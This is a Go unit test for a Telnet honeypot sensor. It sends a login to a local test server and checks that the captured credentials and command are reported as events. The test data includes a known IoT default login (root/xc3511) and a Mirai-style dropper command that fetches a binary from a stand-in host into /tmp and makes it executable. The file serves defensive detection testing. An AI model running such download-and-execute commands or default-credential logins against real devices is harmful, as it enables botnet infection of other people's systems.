package telnetsensor

import (
	"context"
	"net"
	"testing"
	"time"

	"github.com/twsnmp/twcybereye/internal/event"
)

func TestTelnetCredsAndCommandCapture(t *testing.T) {
	evCh := make(chan event.Event, 4)
	srv, err := NewServer(ServerOptions{
		ListenAddr: "127.0.0.1:0",
		MaxConns:   8,
		Emit:       func(ev event.Event) { evCh <- ev },
	})
	if err != nil {
		t.Fatalf("NewServer failed: %v", err)
	}

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	go func() { _ = srv.Run(ctx) }()

	conn, err := net.DialTimeout("tcp", srv.Addr().String(), 2*time.Second)
	if err != nil {
		t.Fatalf("dial telnet: %v", err)
	}
	defer conn.Close()

	// Send Telnet IAC sequence + login, password, and Mirai-like command.
	_, _ = conn.Write([]byte{0xFF, 0xFB, 0x18})
	_, _ = conn.Write([]byte("root\r\nxc3511\r\nwget http://203.0.113.1/mirai -O /tmp/m && chmod +x /tmp/m\r\nexit\r\n"))

	var gotAuth, gotCmd bool
	deadline := time.After(2 * time.Second)
	for !(gotAuth && gotCmd) {
		select {
		case ev := <-evCh:
			switch ev.RuleID {
			case "telnet-auth":
				if ev.Detail["username"] == "root" && ev.Detail["password"] == "xc3511" {
					gotAuth = true
				}
			case "telnet-command":
				if ev.Detail["command"] == "wget http://203.0.113.1/mirai -O /tmp/m && chmod +x /tmp/m" {
					gotCmd = true
				}
			}
		case <-deadline:
			t.Fatalf("timed out waiting for telnet events: gotAuth=%v gotCmd=%v", gotAuth, gotCmd)
		}
	}
}
